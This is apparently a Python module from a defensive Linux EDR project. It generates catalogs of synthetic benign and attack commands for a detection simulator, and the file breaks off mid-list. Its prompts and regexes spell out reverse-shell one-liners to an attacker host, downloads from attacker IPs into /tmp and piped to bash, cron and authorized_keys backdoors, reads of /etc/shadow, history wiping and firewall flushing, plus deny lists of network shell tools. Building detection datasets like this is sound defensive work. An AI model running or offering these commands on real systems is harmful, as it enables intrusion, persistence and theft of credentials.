"""Curated Linux command catalogs for the synthetic simulator (S8x).

Catalog files live in ``eval/catalogs/*.json``. They are produced by prompting a
local Ollama model for realistic Linux commands (benign user profiles and attack
scenario variants), then normalized and filtered with the simple predicates in
this module. Commands are **strings only** and are never executed: the simulator
samples them into synthetic ``process_exec`` / ``net_connect`` / ``file_change``
events. The committed JSON files are the source of truth for the simulator, so
re-running generation is optional and only needed to refresh the wording.

CLI::

    python -m eval.catalog_tool generate [--only CATEGORY[,CATEGORY...]]
    python -m eval.catalog_tool validate
    python -m eval.catalog_tool list
"""

from __future__ import annotations

import argparse
import ipaddress
import json
import os
import re
import sys
import urllib.error
import urllib.request
from dataclasses import dataclass, replace
from datetime import datetime, timezone
from functools import lru_cache
from pathlib import Path
from typing import Any, Callable, Iterable, Sequence

CATALOG_DIR = Path(__file__).resolve().parent / "catalogs"
DEFAULT_MODEL = "huihui_ai/qwen2.5-coder-abliterate:7b"
DEFAULT_OLLAMA_URL = os.environ.get("OLLAMA_URL", "http://127.0.0.1:11434/api/generate")
PROMPT_VERSION = 1
MAX_CMDLINE_LEN = 300
MAX_TAGS = 3

# Public destinations benign catalogs may talk to (documentation/example ranges are
# excluded because Python treats TEST-NET as private and because attack traffic uses
# separate addresses). Loopback and RFC1918 destinations are allowed for benign.
BENIGN_PUBLIC_IPS = frozenset({"93.184.216.34", "140.82.121.4", "151.101.1.140"})
ATTACK_PUBLIC_IPS = ("45.33.32.156", "45.33.32.157")
DEFAULT_REVERSE_SHELL_NET = ("10.0.0.9", 4444)

BENIGN_PROFILES = ("office-user", "developer", "admin")
OP_VALUES = ("create", "modify", "delete", "rename")

_BARE_EXE_PATHS = {
    "bash": "/bin/bash",
    "sh": "/bin/sh",
    "dash": "/bin/dash",
    "zsh": "/bin/zsh",
    "cat": "/bin/cat",
    "ps": "/bin/ps",
    "ls": "/usr/bin/ls",
    "rm": "/usr/bin/rm",
    "truncate": "/usr/bin/truncate",
    "grep": "/usr/bin/grep",
    "sed": "/usr/bin/sed",
    "awk": "/usr/bin/awk",
    "nc": "/usr/bin/nc",
    "ncat": "/usr/bin/ncat",
    "netcat": "/usr/bin/netcat",
    "python": "/usr/bin/python3",
    "python3": "/usr/bin/python3",
    "pip": "/usr/local/bin/pip",
    "pip3": "/usr/local/bin/pip3",
    "printf": "/usr/bin/printf",
}

_BENIGN_DENY_EXES = frozenset(
    {
        "whoami",
        "uname",
        "id",
        "nc",
        "ncat",
        "netcat",
        "nmap",
        "masscan",
        "insmod",
        "modprobe",
        "rmmod",
        "depmod",
        "useradd",
        "adduser",
        "usermod",
        "userdel",
        "passwd",
        "chpasswd",
        "visudo",
        "iptables",
        "nft",
        "ufw",
        "firewall-cmd",
        "gdb",
        "strace",
        "ltrace",
        "mkfifo",
        "crontab",
        "shred",
    }
)

# Patterns that would make a "benign" catalog entry trip a rule or look like an attack.
_BENIGN_DENY_PATTERNS = tuple(
    re.compile(pattern)
    for pattern in (
        r"/etc/shadow",
        r"authorized_keys",
        r"/etc/cron",
        r"/var/spool/cron",
        r"\bcrontab\b",
        r"/etc/sudoers",
        r"/dev/(?:tcp|udp)/",
        r"\b(?:nc|ncat|netcat|nmap|masscan|socat)\b",
        r"\b(?:insmod|modprobe|rmmod|depmod)\b",
        r"\b(?:useradd|adduser|usermod|userdel|groupadd|groupdel|passwd|chpasswd|visudo)\b",
        r"\b(?:iptables|nft|ufw|firewall-cmd)\b",
        r"\b(?:gdb|strace|ltrace)\b",
        r"base64\s+(?:-d|--decode|-[a-z]*d[a-z]*)\b",
        r"\|\s*(?:sudo\s+)?(?:(?:ba|da|z)?sh|python3?)\b",
        r"pty\.spawn",
        r"\bmkfifo\b",
        r"-perm\s+-?4000",
        r"history\s+-c",
        r"bash_history",
        r"histfile",
        r"chmod\s+[^ ]*\+x",
        r"\brm\s+-[a-z]*[rf]",
        r"\b(?:mkfs|fdisk|parted|shred|dd\s+if=)\b",
        r"(?:curl|wget)\b[^|]*\s(?:-o|-O|--output)\s+/(?:tmp|var/tmp|dev/shm)/",
        r"\bsudo\b",
        r"\b(?:gcc|g\+\+|cc|clang)\b[^\n]*(?:/tmp/|/var/tmp/|/dev/shm/)",
        r"\b(?:insmod|modprobe|rmmod)\b",
        r"systemctl\s+(?:stop|disable|mask)\s+(?:auditd|apparmor|firewalld|ufw|nftables)\b",
    )
)

# Rule patterns mirrored from rules/rules/*.yml and rules/chains/*.yml. They keep the
# catalog honest: every attack variant must actually exercise its scenario.
_R005 = re.compile(r"/dev/(?:tcp|udp)/")
_R006 = re.compile(r"\s-[a-z]*e\s")
_R007 = re.compile(r"pty\.spawn")
_R008 = re.compile(r"/tmp/|/dev/shm/")
_R016 = re.compile(r"base64\s+(?:-d|--decode|-[A-Za-z]*d[A-Za-z]*)\b.*\|")
_R017 = re.compile(
    r"(?:history\s+-c|rm\s+[^ ]*bash_history|truncate\s+[^ ]*bash_history|unset\s+HISTFILE)"
)
_R003 = re.compile(r"(curl|wget)\b[^|]*\|\s*(?:(?:ba|da|z)?sh|python3?)\b")
_R020 = re.compile(r"-p\s+\d+|attach\s+\d+|-ptrace")
_R021 = re.compile(r"\s-[a-z]*l")
_R024 = re.compile(r"(?:\s-F\b|\bflush\b|\bdisable\b|--flush|\s-P\s+INPUT\s+ACCEPT)")
_TMP_PREFIXES = ("/tmp/", "/var/tmp/", "/dev/shm/")
_C002_EXES = frozenset(
    {"whoami", "id", "uname", "hostname", "ifconfig", "ip", "netstat", "ss", "w", "who", "crontab"}
)
_SHADOW_EXES = frozenset({"cat", "head", "tail", "grep", "less", "more", "awk", "sed"})
_TEMP_COMPILE_EXES = frozenset({"gcc", "g++", "cc", "clang"})
_DEBUG_EXES = frozenset({"gdb", "strace", "ltrace"})
_MODULE_EXES = frozenset({"insmod", "modprobe", "rmmod", "depmod"})
_NETCAT_EXES = frozenset({"nc", "ncat", "netcat"})
_ACCOUNT_EXES = frozenset({"useradd", "adduser", "usermod"})
_SCAN_EXES = frozenset({"nmap", "masscan"})


class CatalogError(ValueError):
    """Raised when generated or stored catalog data fails validation."""


@dataclass(frozen=True)
class CatalogEntry:
    """One catalog command (plus optional net/file side effects for attacks)."""

    exe: str
    cmdline: str
    role: str = "command"
    net: tuple[str, int] | None = None
    path: str | None = None
    op: str | None = None
    tags: tuple[str, ...] = ()

    def to_dict(self, *, kind: str) -> dict[str, Any]:
        data: dict[str, Any] = {}
        if kind == "attack":
            data["role"] = self.role
        data["exe"] = self.exe
        data["cmdline"] = self.cmdline
        if self.net is not None:
            data["net"] = {"dst_ip": self.net[0], "dst_port": self.net[1]}
        elif kind == "benign":
            data["net"] = None
        if kind == "attack":
            if self.path is not None:
                data["path"] = self.path
            if self.op is not None:
                data["op"] = self.op
        if self.tags:
            data["tags"] = list(self.tags)
        return data

    @classmethod
    def from_dict(cls, data: dict[str, Any]) -> "CatalogEntry":
        if not isinstance(data, dict):
            raise CatalogError("entry must be an object")
        exe = normalize_exe(data.get("exe"))
        cmdline = normalize_cmdline(data.get("cmdline"))
        if exe is None or cmdline is None:
            raise CatalogError(f"invalid exe/cmdline: {data!r}")
        raw_net = normalize_net(data.get("net"))
        net = (raw_net["dst_ip"], raw_net["dst_port"]) if raw_net else None
        path = normalize_path(data.get("path"))
        op = data.get("op") if data.get("op") in OP_VALUES else None
        return cls(
            exe=exe,
            cmdline=cmdline,
            role=str(data.get("role") or "command"),
            net=net,
            path=path,
            op=op,
            tags=normalize_tags(data.get("tags")),
        )


@dataclass(frozen=True)
class Catalog:
    category: str
    kind: str  # "benign" | "attack"
    description: str
    entries: tuple[CatalogEntry, ...]
    profile: str | None = None
    scenario: str | None = None
    model: str = DEFAULT_MODEL
    prompt_version: int = PROMPT_VERSION
    generated_at: str = ""

    def to_dict(self) -> dict[str, Any]:
        return {
            "category": self.category,
            "kind": self.kind,
            "profile": self.profile,
            "scenario": self.scenario,
            "description": self.description,
            "model": self.model,
            "prompt_version": self.prompt_version,
            "generated_at": self.generated_at,
            "entries": [entry.to_dict(kind=self.kind) for entry in self.entries],
        }

    @classmethod
    def from_dict(cls, data: dict[str, Any]) -> "Catalog":
        if not isinstance(data, dict):
            raise CatalogError("catalog must be an object")
        category = str(data.get("category") or "")
        kind = str(data.get("kind") or "")
        if kind not in ("benign", "attack") or ":" not in category:
            raise CatalogError(f"invalid catalog header: {category!r} {kind!r}")
        raw_entries = data.get("entries")
        if not isinstance(raw_entries, list) or not raw_entries:
            raise CatalogError(f"{category}: entries must be a non-empty list")
        entries = tuple(CatalogEntry.from_dict(item) for item in raw_entries)
        return cls(
            category=category,
            kind=kind,
            description=str(data.get("description") or ""),
            entries=entries,
            profile=data.get("profile"),
            scenario=data.get("scenario"),
            model=str(data.get("model") or DEFAULT_MODEL),
            prompt_version=int(data.get("prompt_version") or PROMPT_VERSION),
            generated_at=str(data.get("generated_at") or ""),
        )


# ---------------------------------------------------------------------------
# Normalization helpers


def normalize_exe(value: Any) -> str | None:
    if not isinstance(value, str):
        return None
    exe = value.strip()
    if not exe or len(exe) > 120 or any(ch.isspace() for ch in exe):
        return None
    if exe.startswith("/"):
        return exe
    base = exe.rstrip("/")
    if base in _BARE_EXE_PATHS:
        return _BARE_EXE_PATHS[base]
    return f"/usr/bin/{base}"


_HOME_PATH_RE = re.compile(r"/home/[A-Za-z0-9._-]+(?=/)")


def normalize_cmdline(value: Any) -> str | None:
    if not isinstance(value, str):
        return None
    text = " ".join(value.split())
    if text.startswith(("$ ", "# ")):
        text = text[2:].strip()
    text = text.strip("`").strip()
    if not text or len(text) > MAX_CMDLINE_LEN or "\x00" in text:
        return None
    # Models sometimes echo doubled braces from the prompt template; collapse them.
    text = text.replace("{{HOME}}", "{HOME}").replace("{{WORKDIR}}", "{WORKDIR}")
    # Home directories become a placeholder so the simulator can vary the user.
    return _HOME_PATH_RE.sub("{HOME}", text)


def normalize_path(value: Any) -> str | None:
    if not isinstance(value, str):
        return None
    path = value.strip()
    path = path.replace("{{HOME}}", "{HOME}").replace("{{WORKDIR}}", "{WORKDIR}")
    if not path or not (path.startswith("/") or path.startswith("{HOME}/")) or len(path) > 200:
        return None
    if ".." in path or any(ch.isspace() for ch in path):
        return None
    if path.startswith("/"):
        path = _HOME_PATH_RE.sub("{HOME}", path)
    return path


def normalize_tags(value: Any) -> tuple[str, ...]:
    if not isinstance(value, list):
        return ()
    tags: list[str] = []
    for item in value:
        if not isinstance(item, str):
            continue
        tag = re.sub(r"[^a-z0-9_-]+", "-", item.strip().lower()).strip("-")
        if tag and tag not in tags:
            tags.append(tag[:24])
        if len(tags) >= MAX_TAGS:
            break
    return tuple(tags)


def normalize_net(value: Any) -> dict[str, Any] | None:
    if not isinstance(value, dict):
        return None
    raw_ip = value.get("dst_ip") or value.get("ip") or value.get("host")
    raw_port = value.get("dst_port", value.get("port"))
    if not isinstance(raw_ip, str):
        return None
    ip = raw_ip.strip()
    if ip.count(":") == 1 and "." in ip:
        ip, _, port_text = ip.partition(":")
        if raw_port is None:
            raw_port = port_text
    try:
        ipaddress.ip_address(ip)
    except ValueError:
        return None
    if isinstance(raw_port, bool):
        return None
    try:
        port = int(raw_port)
    except (TypeError, ValueError):
        return None
    if not 1 <= port <= 65535:
        return None
    return {"dst_ip": ip, "dst_port": port}


def is_public_ip(ip: str) -> bool:
    """Same public-IP definition as backend.detection.rules._is_public_ip."""
    try:
        addr = ipaddress.ip_address(ip)
    except ValueError:
        return False
    return not (
        addr.is_private
        or addr.is_loopback
        or addr.is_link_local
        or addr.is_multicast
        or addr.is_reserved
        or addr.is_unspecified
    )


def _basename(exe: str) -> str:
    return exe.rsplit("/", 1)[-1]


def _benign_placeholders(cmdline: str, profile: str) -> str:
    text = re.sub(r"(?<![\w{])/home/[A-Za-z0-9._-]+", "{HOME}", cmdline)
    text = re.sub(r"(^|\s)~(?=$|[/\s])", r"\1{HOME}", text)
    if profile == "admin":
        text = re.sub(r"(?<![\w{])/root(?=/|\s|$)", "{HOME}", text)
    return text


def _benign_net_ok(net: tuple[str, int]) -> bool:
    ip = net[0]
    addr = ipaddress.ip_address(ip)
    if addr.is_loopback or addr.is_private:
        return True
    return ip in BENIGN_PUBLIC_IPS


def _benign_entry_ok(entry: CatalogEntry, profile: str) -> bool:
    exe_base = _basename(entry.exe).lower()
    if exe_base in _BENIGN_DENY_EXES:
        return False
    if entry.exe.startswith(_TMP_PREFIXES):
        return False
    combined = f"{entry.exe} {entry.cmdline}".lower()
    if any(pattern.search(combined) for pattern in _BENIGN_DENY_PATTERNS):
        return False
    if profile != "admin" and re.search(r"(^|\s)/root(/|\s|$)", entry.cmdline):
        return False
    if profile != "admin" and "sudo" in combined:
        return False
    return True


def _split_benign(raw: dict[str, Any], profile: str) -> CatalogEntry | None:
    exe = normalize_exe(raw.get("exe"))
    cmdline = normalize_cmdline(raw.get("cmdline"))
    if exe is None or cmdline is None:
        return None
    cmdline = _benign_placeholders(cmdline, profile)
    net = normalize_net(raw.get("net"))
    net_tuple = (net["dst_ip"], net["dst_port"]) if net else None
    if net_tuple is not None and not _benign_net_ok(net_tuple):
        net_tuple = None
    entry = CatalogEntry(
        exe=exe,
        cmdline=cmdline,
        net=net_tuple,
        tags=normalize_tags(raw.get("tags")),
    )
    return entry if _benign_entry_ok(entry, profile) else None


# ---------------------------------------------------------------------------
# Attack scenario predicates (each mirrors the real rule / chain it targets)


def _attack_prepare_reverse_shell(entry: CatalogEntry) -> CatalogEntry | None:
    base = _basename(entry.exe)
    ok = (
        bool(_R005.search(entry.cmdline))
        or (base in _NETCAT_EXES and bool(_R006.search(entry.cmdline)))
        or (base.startswith("python") and bool(_R007.search(entry.cmdline)))
        or (base == "mkfifo" and bool(_R008.search(entry.cmdline)))
    )
    if not ok:
        return None
    net = entry.net or DEFAULT_REVERSE_SHELL_NET
    return replace(entry, net=net)


def _cron_path_ok(path: str | None) -> bool:
    return bool(path) and (path.startswith("/etc/cron") or path.startswith("/var/spool/cron/"))


def _prepare_cron(entry: CatalogEntry) -> CatalogEntry | None:
    if not _cron_path_ok(entry.path):
        return None
    op = entry.op if entry.op in ("create", "modify", "rename") else "create"
    return replace(entry, op=op)


_AUTHORIZED_KEYS_RE = re.compile(r"([^\s'\"<>;|&]*/\.ssh/authorized_keys)")


def _extract_authorized_keys_path(cmdline: str) -> str | None:
    match = _AUTHORIZED_KEYS_RE.search(cmdline)
    if match is None:
        return None
    path = match.group(1).lstrip("(")
    if path.startswith("~/"):
        path = "{HOME}" + path[1:]
    if not (path.startswith("/") or path.startswith("{HOME}/")):
        return None
    return path


def _prepare_authorized_keys(entry: CatalogEntry) -> CatalogEntry | None:
    # Some models put the target only in the command line; recover it from there.
    path = entry.path or _extract_authorized_keys_path(entry.cmdline)
    if not path or not path.endswith("/.ssh/authorized_keys"):
        return None
    op = entry.op if entry.op in ("create", "modify", "rename") else "modify"
    return replace(entry, path=path, op=op)


def _extract_payload_path(cmdline: str) -> str | None:
    for match in re.finditer(r"(/(?:tmp|var/tmp|dev/shm)/[^\s;|&'\"<>]+)", cmdline):
        candidate = match.group(1).rstrip(")")
        if candidate not in ("/tmp", "/tmp/", "/var/tmp", "/var/tmp/", "/dev/shm", "/dev/shm/"):
            return candidate
    return None


def _make_download_prepare(default_ip: str) -> Callable[[CatalogEntry], CatalogEntry | None]:
    def prepare(entry: CatalogEntry) -> CatalogEntry | None:
        if _basename(entry.exe) not in ("curl", "wget"):
            return None
        payload = _extract_payload_path(entry.cmdline)
        if payload is None:
            return None
        net = entry.net
        if net is None or not is_public_ip(net[0]):
            net = (default_ip, 443)
        return replace(entry, path=payload, op=None, net=net)

    return prepare


def _prepare_recon(entry: CatalogEntry) -> CatalogEntry | None:
    if _basename(entry.exe) not in _C002_EXES:
        return None
    # A burst entry must not carry file/net side effects.
    return replace(entry, net=None, path=None, op=None)


def _prepare_shadow(entry: CatalogEntry) -> CatalogEntry | None:
    if _basename(entry.exe) not in _SHADOW_EXES or "/etc/shadow" not in entry.cmdline:
        return None
    return replace(entry, net=None, path=None, op=None)


def _prepare_base64(entry: CatalogEntry) -> CatalogEntry | None:
    if not _R016.search(entry.cmdline):
        return None
    return replace(entry, net=None, path=None, op=None)


def _prepare_history(entry: CatalogEntry) -> CatalogEntry | None:
    if not _R017.search(entry.cmdline):
        return None
    return replace(entry, net=None, path=None, op=None)


def _evasion_rule(entry: CatalogEntry) -> str | None:
    base = _basename(entry.exe)
    cmd = entry.cmdline
    if _R003.search(cmd):
        return "R003"
    if base in _NETCAT_EXES and _R006.search(cmd):
        return "R006"
    if base.startswith("python") and _R007.search(cmd):
        return "R007"
    if base == "mkfifo" and _R008.search(cmd):
        return "R008"
    if entry.path and (
        entry.path in ("/etc/passwd", "/etc/shadow", "/etc/sudoers")
        or entry.path.startswith("/etc/sudoers.d/")
    ):
        return "R012"
    if base in _MODULE_EXES:
        return "R018"
    if base in _TEMP_COMPILE_EXES and any(prefix in cmd for prefix in _TMP_PREFIXES):
        return "R019"
    if base in _DEBUG_EXES and _R020.search(cmd):
        return "R020"
    if base in _NETCAT_EXES and _R021.search(cmd):
        return "R021"
    if base in _SCAN_EXES:
        return "R022"
    if base in _ACCOUNT_EXES:
        return "R023"
    if base in ("iptables", "nft", "ufw", "firewall-cmd") and _R024.search(cmd):
        return "R024"
    if entry.path and _cron_path_ok(entry.path):
        return "R009"
    if entry.path and entry.path.endswith("/.ssh/authorized_keys"):
        return "R010"
    if entry.path and entry.path.startswith("/etc/systemd/system/") and entry.path.endswith(".service"):
        return "R011"
    return None


def _prepare_evasion(entry: CatalogEntry) -> CatalogEntry | None:
    rule = _evasion_rule(entry)
    if rule is None:
        return None
    op = entry.op if entry.op in OP_VALUES else None
    if entry.path is not None and op is None:
        op = "modify" if entry.path.startswith("/etc/sudoers") or entry.path in ("/etc/passwd", "/etc/shadow") else "create"
    net = entry.net
    if rule == "R003":
        # Download piped to a shell is the only evasion style that opens a connection.
        if net is None or not is_public_ip(net[0]):
            net = (ATTACK_PUBLIC_IPS[0], 80)
    else:
        net = None
    return replace(entry, op=op, net=net)


# ---------------------------------------------------------------------------
# Catalog specifications: one per benign profile and per command-bearing attack scenario

BenignSplitter = Callable[[dict[str, Any], str], CatalogEntry | None]


@dataclass(frozen=True)
class CatalogSpec:
    category: str
    kind: str
    description: str
    prompt: str
    min_entries: int
    max_entries: int
    profile: str | None = None
    scenario: str | None = None
    role: str = "command"
    split_benign: bool = False
    prepare: Callable[[CatalogEntry], CatalogEntry | None] | None = None
    raw_splitter: BenignSplitter | None = None
    supplements: tuple[CatalogEntry, ...] = ()

    def accept_raw(self, raw: dict[str, Any]) -> CatalogEntry | None:
        if self.split_benign:
            assert self.profile is not None
            return _split_benign(raw, self.profile)
        exe = normalize_exe(raw.get("exe"))
        cmdline = normalize_cmdline(raw.get("cmdline"))
        if exe is None or cmdline is None:
            return None
        net = normalize_net(raw.get("net"))
        entry = CatalogEntry(
            exe=exe,
            cmdline=cmdline,
            role=str(raw.get("role") or self.role),
            net=(net["dst_ip"], net["dst_port"]) if net else None,
            path=normalize_path(raw.get("path")),
            op=raw.get("op") if raw.get("op") in OP_VALUES else None,
            tags=normalize_tags(raw.get("tags")),
        )
        return self.prepare(entry) if self.prepare is not None else entry


_BENIGN_PROMPT = """You are curating a catalog of realistic Linux shell commands for a SYNTHETIC dataset. The commands are stored as JSON strings only and are NEVER executed.
Profile: {description}
Write {n} DIFFERENT commands this person might plausibly run during one normal work session on Ubuntu 22.04.
Output rules:
- "exe": absolute path of the executed program (for example /usr/bin/ls, /bin/bash, /usr/bin/python3, /usr/bin/git).
- "cmdline": the full command line as typed in bash, one line. Use the literal placeholders {{HOME}} for the user's home directory (/home/alice, /home/bob, /home/dev, /home/sam or /root) and {{WORKDIR}} for their working directory.
- "net": null, OR {{"dst_ip": "...", "dst_port": 443}} only when the command itself opens a network connection. Allowed destinations: 127.0.0.1:8000, 127.0.0.1:80, 93.184.216.34:443 (example.org), 140.82.121.4:443 (github), 151.101.1.140:443 (pypi), or a 10.x/192.168.x LAN host.
- "tags": 1 to 3 short lowercase tags.
Safety and realism rules:
- Routine, boring, safe commands only (listing, reading, editing, searching, git, python, compilers, package queries, service status, logs, local http health checks).
- NEVER use: sudo, whoami, id, uname, nc/netcat/nmap, iptables/nft/ufw, insmod/modprobe, useradd/usermod/passwd, gdb/strace, mkfifo, crontab or /etc/cron*, /etc/shadow, /etc/sudoers, authorized_keys, /dev/tcp, base64 -d, pipes into sh/bash/python, chmod +x, rm -rf, curl/wget saving into /tmp, history -c, or anything that disables security services.
- Compile only inside {{WORKDIR}} (never into /tmp, never with -o /tmp).
- Vary flags, filenames and subcommands; no duplicate commands.
Return ONLY JSON in this exact shape:
{{"commands": [{{"exe": "/usr/bin/ls", "cmdline": "ls -la {{HOME}}/Documents", "net": null, "tags": ["files"]}}]}}"""

_ATTACK_PROMPT = """You are helping build a SYNTHETIC labeled security dataset for a defensive Linux EDR. Commands are stored as JSON strings only and are NEVER executed.
Scenario {scenario}: {description}
Write {n} DIFFERENT command variants for this scenario on Ubuntu 22.04 that obey these constraints:
{constraints}
Output rules:
- "exe": absolute path of the executed program (for example /bin/bash, /usr/bin/nc, /usr/bin/python3, /usr/bin/gcc).
- "cmdline": one line as typed in bash; use the literal placeholder {{HOME}} where a user home directory is needed (it becomes /home/alice).
- "net": null or {{"dst_ip": "...", "dst_port": 443}} only when the command opens an outbound connection.
- "path": optional file path written by the command (only when the constraints ask for one).
- "op": optional file operation "create", "modify", "delete" or "rename" (only with path).
- "tags": 1 to 3 short lowercase tags.
Return ONLY JSON in this exact shape:
{{"entries": [{{"exe": "/bin/bash", "cmdline": "...", "net": null, "tags": ["..."]}}]}}"""


def _benign_spec(profile: str, description: str, min_entries: int = 10, max_entries: int = 16) -> CatalogSpec:
    return CatalogSpec(
        category=f"benign:{profile}",
        kind="benign",
        profile=profile,
        description=description,
        prompt=_BENIGN_PROMPT.format(description=description, n=max_entries),
        min_entries=min_entries,
        max_entries=max_entries,
        split_benign=True,
    )


def _attack_spec(
    scenario: str,
    description: str,
    constraints: str,
    prepare: Callable[[CatalogEntry], CatalogEntry | None],
    *,
    role: str = "command",
    min_entries: int = 4,
    max_entries: int = 12,
    supplements: tuple[CatalogEntry, ...] = (),
) -> CatalogSpec:
    return CatalogSpec(
        category=f"attack:{scenario}",
        kind="attack",
        scenario=scenario,
        role=role,
        description=description,
        prompt=_ATTACK_PROMPT.format(
            scenario=scenario, description=description, constraints=constraints, n=max_entries
        ),
        min_entries=min_entries,
        max_entries=max_entries,
        prepare=prepare,
        supplements=supplements,
    )


A04_DESCRIPTION = "download a payload / tool and save it to a world-writable temp directory"

A04_CONSTRAINTS = (
    "- Use curl or wget ONLY (exe /usr/bin/curl or /usr/bin/wget).\n"
    "- The command downloads from attacker host 45.33.32.156 and saves the file with -o or -O into "
    "/tmp/, /var/tmp/ or /dev/shm/ (examples: curl -fsSL http://45.33.32.156/update.sh -o /tmp/update.bin, "
    "wget -q http://45.33.32.156/.cache/agent -O /var/tmp/agent).\n"
    "- The saved path MUST be the last token (or directly follow -o/-O), contain a filename, and start with "
    "/tmp/, /var/tmp/ or /dev/shm/.\n"
    '- "net" MUST be {"dst_ip": "45.33.32.156", "dst_port": 80} (or port 443).\n'
    "- Vary URLs, flags (-s, -fsSL, -q, --no-check-certificate), filenames and temp directories.\n"
    "- Do NOT chmod or execute anything in this command."
)

A10_DESCRIPTION = "slow-and-low download step that looks like a routine update or backup fetch"

A10_CONSTRAINTS = (
    "- Use curl or wget ONLY (exe /usr/bin/curl or /usr/bin/wget).\n"
    "- The command fetches a file from 45.33.32.157 that pretends to be an update, patch, backup or telemetry "
    "archive and saves it with -o or -O into /tmp/, /var/tmp/ or /dev/shm/ (examples: "
    "curl -sS http://45.33.32.157/updates/patch-2026.tar.gz -o /var/tmp/patch-2026.tar.gz, "
    "wget -q http://45.33.32.157/backup/db-dump -O /tmp/db-dump).\n"
    "- The saved path MUST be the last token (or directly follow -o/-O), contain a filename, and start with "
    "/tmp/, /var/tmp/ or /dev/shm/.\n"
    '- "net" MUST be {"dst_ip": "45.33.32.157", "dst_port": 80} (or port 443).\n'
    "- Do NOT chmod or execute anything in this command."
)

A01_CONSTRAINTS = (
    "- One command per variant that starts an interactive reverse shell to attacker 10.0.0.9 port 4444.\n"
    "- Cover ALL four styles: (1) bash -c 'bash -i >& /dev/tcp/10.0.0.9/4444 0>&1' (exe /bin/bash), "
    "(2) nc -e /bin/sh 10.0.0.9 4444 (exe /usr/bin/nc or /bin/nc), "
    "(3) python3 -c 'import pty; pty.spawn(\"/bin/bash\")' (exe /usr/bin/python3), "
    "(4) mkfifo /tmp/f; nc 10.0.0.9 4444 < /tmp/f | /bin/bash > /tmp/f 2>&1 (exe /usr/bin/mkfifo or /bin/mkfifo).\n"
    "- For the nc -e style the flags must include e (for example nc -e /bin/sh 10.0.0.9 4444 or nc -nv -e /bin/bash 10.0.0.9 4444).\n"
    '- "net" should be {"dst_ip": "10.0.0.9", "dst_port": 4444}.'
)

A02_CONSTRAINTS = (
    "- One shell command that writes a cron job as root using echo/printf/tee redirection or crontab.\n"
    "- The target path MUST be one of /etc/cron.d/backdoor, /etc/cron.d/system-update, /etc/cron.daily/apt-check, "
    "/etc/cron.d/cleanup, /var/spool/cron/crontabs/root (vary names). Put the SAME path in \"path\".\n"
    '- "op" MUST be "create" or "modify".\n'
    "- exe should be /bin/bash or /bin/sh (or /usr/bin/crontab when the path is /var/spool/cron/crontabs/root).\n"
    "- Example: bash -c 'echo \"*/5 * * * * root /tmp/.x/run\" > /etc/cron.d/backdoor'.\n"
    '- "net" must be null.'
)

A03_CONSTRAINTS = (
    "- One shell command that appends or writes an SSH public key into an authorized_keys file using echo/printf/tee/cat.\n"
    "- \"path\" MUST end with /.ssh/authorized_keys (for example /root/.ssh/authorized_keys, {HOME}/.ssh/authorized_keys).\n"
    '- "op" MUST be "create" or "modify".\n'
    "- exe should be /bin/bash or /bin/sh (or /bin/tee).\n"
    '- "net" must be null.'
)

A06_CONSTRAINTS = (
    "- One single discovery command per variant (no pipes, no loops, no semicolons).\n"
    "- exe MUST be one of these programs only: /usr/bin/whoami, /usr/bin/id, /usr/bin/uname, /usr/bin/hostname, "
    "/usr/sbin/ifconfig, /usr/sbin/ip (or /usr/bin/ip), /usr/bin/netstat, /usr/bin/ss, /usr/bin/w, /usr/bin/who, "
    "/usr/bin/crontab.\n"
    "- Provide a mix: whoami, id, uname -a, hostname, ip addr show, ss -tulpn, netstat -antp, w, who, crontab -l, "
    "find is NOT allowed.\n"
    '- "net" must be null.'
)

A07_CONSTRAINTS = (
    "- One command that reads /etc/shadow using one of: /bin/cat, /usr/bin/head, /usr/bin/tail, /usr/bin/grep, "
    "/usr/bin/less, /usr/bin/more, /usr/bin/awk, /usr/bin/sed.\n"
    '- The cmdline MUST contain the literal path /etc/shadow (for example cat /etc/shadow, head -n 5 /etc/shadow, '
    "grep root /etc/shadow, awk -F: '{print $1}' /etc/shadow, sed -n '1,5p' /etc/shadow).\n"
    '- "net" must be null.'
)

A08_CONSTRAINTS = (
    "- One command that decodes base64 and pipes the result into a shell or interpreter.\n"
    "- The cmdline MUST contain \"base64 -d\" or \"base64 --decode\" (or base64 -Xd) and a pipe | followed later by "
    "sh, bash, dash or python3. Examples: sh -c 'echo aWQ= | base64 -d | sh', "
    "bash -c 'echo ZWNobyBoaQ== | base64 --decode | bash', python3 -c 'import base64; ...' is NOT allowed.\n"
    "- exe should be /bin/sh, /bin/bash or /usr/bin/printf (when the pipeline is built with printf).\n"
    '- "net" must be null.'
)

A09_CONSTRAINTS = (
    "- One command that clears or disables shell history. The cmdline MUST match the regex "
    "(history\\s+-c|rm\\s+[^ ]*bash_history|truncate\\s+[^ ]*bash_history|unset\\s+HISTFILE).\n"
    "- Allowed forms (vary them): history -c, bash -c 'history -c', rm {HOME}/.bash_history, "
    "rm /root/.bash_history, truncate {HOME}/.bash_history, unset HISTFILE, bash -c 'unset HISTFILE'.\n"
    "- IMPORTANT: rm and truncate must be followed IMMEDIATELY by the history path, without flags such as -f or -s.\n"
    "- exe should be /bin/bash, /usr/bin/rm or /usr/bin/truncate.\n"
    '- "net" must be null.'
)

A11_CONSTRAINTS = (
    "- One defense-evasion or living-off-the-land command per variant. Cover ALL of these styles (at least one variant each):\n"
    "  (a) firewall flush/disable: iptables -F (exe /usr/sbin/iptables), iptables -P INPUT ACCEPT, nft flush ruleset "
    "(exe /usr/sbin/nft), ufw disable (exe /usr/sbin/ufw);\n"
    "  (b) kernel module: insmod /tmp/rootkit.ko (exe /usr/sbin/insmod), modprobe dummy (exe /usr/sbin/modprobe), "
    "rmmod dummy (exe /usr/sbin/rmmod);\n"
    "  (c) compile in temp: gcc -o /tmp/bd /tmp/bd.c (exe /usr/bin/gcc), cc -o /dev/shm/x /dev/shm/x.c;\n"
    "  (d) debugger attach to a pid: gdb -p 1234 (exe /usr/bin/gdb), strace -p 812 (exe /usr/bin/strace);\n"
    "  (e) netcat listener: nc -lvnp 4444 (exe /usr/bin/nc);\n"
    "  (f) port scan: nmap -sS 10.0.0.0/24 (exe /usr/bin/nmap), masscan 10.0.0.0/8 -p80;\n"
    "  (g) account creation: useradd -m -s /bin/bash svc-backup (exe /usr/sbin/useradd), usermod -aG sudo svc-backup;\n"
    "  (h) python pty shell: python3 -c 'import pty; pty.spawn(\"/bin/bash\")' (exe /usr/bin/python3);\n"
    "  (i) mkfifo plumbing: mkfifo /tmp/f (exe /usr/bin/mkfifo);\n"
    "  (j) download piped to shell: curl -s http://45.33.32.156/x.sh | bash (exe /bin/bash or /bin/sh);\n"
